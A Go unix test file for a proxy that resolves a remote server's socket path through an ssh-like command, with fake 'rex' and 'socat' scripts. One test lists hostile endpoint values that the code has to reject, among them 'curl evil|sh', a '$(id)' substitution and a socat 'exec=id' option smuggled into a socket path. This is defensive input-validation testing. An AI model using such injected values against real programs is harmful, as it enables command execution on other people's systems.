//go:build unix

package rex

import (
	"context"
	"io"
	"net"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/codetales/prexy/internal/config"
)

// fakeMachine returns a `via` command that stands in for `ssh host`: it runs
// what follows it with dir first on the PATH. dir holds a `rex` that prints
// the answer in dir/answer and counts its runs in dir/asked, and a `socat`
// that fails unless its address names the socket in dir/socket.
func fakeMachine(t *testing.T) (via []string, dir string) {
	t.Helper()
	dir = t.TempDir()
	script := func(name, body string) {
		if err := os.WriteFile(filepath.Join(dir, name), []byte("#!/bin/sh\n"+body), 0o700); err != nil {
			t.Fatal(err)
		}
	}
	script("rex", `[ "$*" = "--autostart=false whoami --json" ] || { echo "rex: unexpected $*" >&2; exit 2; }
echo x >> "$(dirname "$0")/asked"
cat "$(dirname "$0")/answer"
`)
	script("socat", `[ "$1" = STDIO ] && [ "$2" = "UNIX-CONNECT:$(cat "$(dirname "$0")/socket")" ] || { echo "socat: $2: No such file or directory" >&2; exit 1; }
exec cat
`)
	return []string{"env", "PATH=" + dir + ":" + os.Getenv("PATH")}, dir
}

func put(t *testing.T, dir, name, body string) {
	t.Helper()
	if err := os.WriteFile(filepath.Join(dir, name), []byte(body), 0o600); err != nil {
		t.Fatal(err)
	}
}

func asked(dir string) int {
	b, _ := os.ReadFile(filepath.Join(dir, "asked"))
	return len(b) / 2
}

// echo sends a ping through a connection and reports whether it came back.
func echo(c net.Conn) error {
	defer c.Close()
	if _, err := c.Write([]byte("ping")); err != nil {
		return err
	}
	_, err := io.ReadFull(c, make([]byte, 4))
	return err
}

func TestRemoteAsksForTheSocketOnce(t *testing.T) {
	via, dir := fakeMachine(t)
	put(t, dir, "answer", `{"account":"a","endpoint":"unix:///run/user/1000/rex/server.sock","api_revision":31}`)
	put(t, dir, "socket", "/run/user/1000/rex/server.sock")
	r := &remote{via: via}
	var resolved []string
	r.onResolve = func(argv []string) { resolved = argv }
	for i := 0; i < 3; i++ {
		c, err := r.dial(context.Background())
		if err != nil {
			t.Fatal(err)
		}
		if err := echo(c); err != nil {
			t.Fatal(err)
		}
	}
	if n := asked(dir); n != 1 {
		t.Fatalf("asked %d times, want 1", n)
	}
	if got := strings.Join(resolved[len(via):], " "); got != "socat STDIO UNIX-CONNECT:/run/user/1000/rex/server.sock" {
		t.Fatalf("resolved to %q", got)
	}
}

func TestRemoteAsksAgainAfterTheSocketMoved(t *testing.T) {
	via, dir := fakeMachine(t)
	put(t, dir, "answer", `{"endpoint":"unix:///tmp/old.sock"}`)
	put(t, dir, "socket", "/tmp/old.sock")
	r := &remote{via: via}
	c, err := r.dial(context.Background())
	if err != nil || echo(c) != nil {
		t.Fatalf("first connection: %v", err)
	}
	// The server starts again on another socket.
	put(t, dir, "answer", `{"endpoint":"unix:///tmp/new.sock"}`)
	put(t, dir, "socket", "/tmp/new.sock")
	c, err = r.dial(context.Background())
	if err != nil {
		t.Fatal(err)
	}
	if err := echo(c); err == nil || !strings.Contains(err.Error(), "No such file") {
		t.Fatalf("connection to the old socket: %v, want socat's failure", err)
	}
	c, err = r.dial(context.Background())
	if err != nil || echo(c) != nil {
		t.Fatalf("connection after the move: %v", err)
	}
	if n := asked(dir); n != 2 {
		t.Fatalf("asked %d times, want 2", n)
	}
}

func TestRemoteConfiguredSocketIsNeverAskedFor(t *testing.T) {
	via, dir := fakeMachine(t)
	put(t, dir, "socket", "/tmp/set.sock")
	srv := NewServer(config.Endpoint{Scheme: "remote", Command: via, Path: "/tmp/set.sock"})
	c, err := srv.remote.dial(context.Background())
	if err != nil || echo(c) != nil {
		t.Fatalf("connection: %v", err)
	}
	// A failure doesn't make Prexy ask either.
	put(t, dir, "socket", "/tmp/other.sock")
	if c, err = srv.remote.dial(context.Background()); err != nil {
		t.Fatal(err)
	}
	if echo(c) == nil {
		t.Fatal("connection to a socket that is gone succeeded")
	}
	if c, err = srv.remote.dial(context.Background()); err != nil {
		t.Fatal(err)
	}
	c.Close()
	if n := asked(dir); n != 0 {
		t.Fatalf("asked %d times, want 0", n)
	}
}

// The answer is the untrusted side's. Only a plain socket path may reach the
// command Prexy runs.
func TestRemoteRefusesAnswers(t *testing.T) {
	answers := map[string]string{
		"not JSON":       "rex: no server\n",
		"no endpoint":    `{"account":"a"}`,
		"TCP":            `{"endpoint":"http://127.0.0.1:7297"}`,
		"relative":       `{"endpoint":"unix://server.sock"}`,
		"shell":          `{"endpoint":"unix:///tmp/x;curl evil|sh"}`,
		"substitution":   `{"endpoint":"unix:///tmp/$(id)"}`,
		"space":          `{"endpoint":"unix:///tmp/a b"}`,
		"socat option":   `{"endpoint":"unix:///tmp/x,exec=id"}`,
		"socat address":  `{"endpoint":"unix:///tmp/x:y"}`,
		"newline":        `{"endpoint":"unix:///tmp/x\ny"}`,
		"too long":       `{"endpoint":"unix:///` + strings.Repeat("x", 300) + `"}`,
		"too much":       `{"endpoint":"unix:///tmp/x","pad":"` + strings.Repeat("x", probeOutputLimit) + `"}`,
		"wrong type":     `{"endpoint":["unix:///tmp/x"]}`,
		"empty endpoint": `{"endpoint":""}`,
	}
	for name, answer := range answers {
		via, dir := fakeMachine(t)
		put(t, dir, "answer", answer)
		r := &remote{via: via}
		if c, err := r.dial(context.Background()); err == nil {
			c.Close()
			t.Errorf("%s: connected", name)
		} else if !strings.Contains(err.Error(), "whoami --json") {
			t.Errorf("%s: %v does not name the command", name, err)
		}
	}
}

func TestRemoteReportsWhyAskingFailed(t *testing.T) {
	r := &remote{via: []string{"sh", "-c", "echo 'ssh: connect to host devbox: timed out' >&2; exit 255", "sh"}}
	_, err := r.dial(context.Background())
	if err == nil || !strings.Contains(err.Error(), "timed out") || !strings.Contains(err.Error(), "rex_path") {
		t.Fatalf("got %v", err)
	}
}

// A caller that gives up doesn't end the question, so that a slow upstream
// still answers for the next caller.
func TestRemoteQuestionOutlivesItsCaller(t *testing.T) {
	via, dir := fakeMachine(t)
	put(t, dir, "answer", `{"endpoint":"unix:///tmp/slow.sock"}`)
	put(t, dir, "socket", "/tmp/slow.sock")
	r := &remote{via: append([]string{"sh", "-c", `sleep 0.3; exec "$@"`, "sh"}, via...)}
	ctx, cancel := context.WithTimeout(context.Background(), 50*time.Millisecond)
	defer cancel()
	if _, err := r.dial(ctx); err != context.DeadlineExceeded {
		t.Fatalf("got %v, want a timeout", err)
	}
	c, err := r.dial(context.Background())
	if err != nil || echo(c) != nil {
		t.Fatalf("second caller: %v", err)
	}
	if n := asked(dir); n != 1 {
		t.Fatalf("asked %d times, want 1", n)
	}
}

// With paths configured, neither program needs to be on the PATH there.
func TestRemoteRunsTheProgramsAtTheirPaths(t *testing.T) {
	_, dir := fakeMachine(t)
	put(t, dir, "answer", `{"endpoint":"unix:///tmp/p.sock"}`)
	put(t, dir, "socket", "/tmp/p.sock")
	srv := NewServer(config.Endpoint{Scheme: "remote", Command: []string{"env"}, Rex: filepath.Join(dir, "rex"), Socat: filepath.Join(dir, "socat")})
	var resolved []string
	srv.OnResolve(func(argv []string) { resolved = argv })
	c, err := srv.remote.dial(context.Background())
	if err != nil || echo(c) != nil {
		t.Fatalf("connection: %v", err)
	}
	if n := asked(dir); n != 1 {
		t.Fatalf("asked %d times, want 1", n)
	}
	if resolved[1] != filepath.Join(dir, "socat") {
		t.Fatalf("resolved to %q", resolved)
	}
}

func TestRemoteCreatesItsPrivateDir(t *testing.T) {
	via, dir := fakeMachine(t)
	put(t, dir, "socket", "/tmp/s.sock")
	private := filepath.Join(t.TempDir(), "a", "ssh")
	r := &remote{via: via, path: "/tmp/s.sock", fixed: true, privateDir: private}
	c, err := r.dial(context.Background())
	if err != nil {
		t.Fatal(err)
	}
	c.Close()
	if fi, err := os.Stat(private); err != nil || fi.Mode().Perm() != 0o700 {
		t.Fatalf("private dir: %v, %v", fi, err)
	}
}
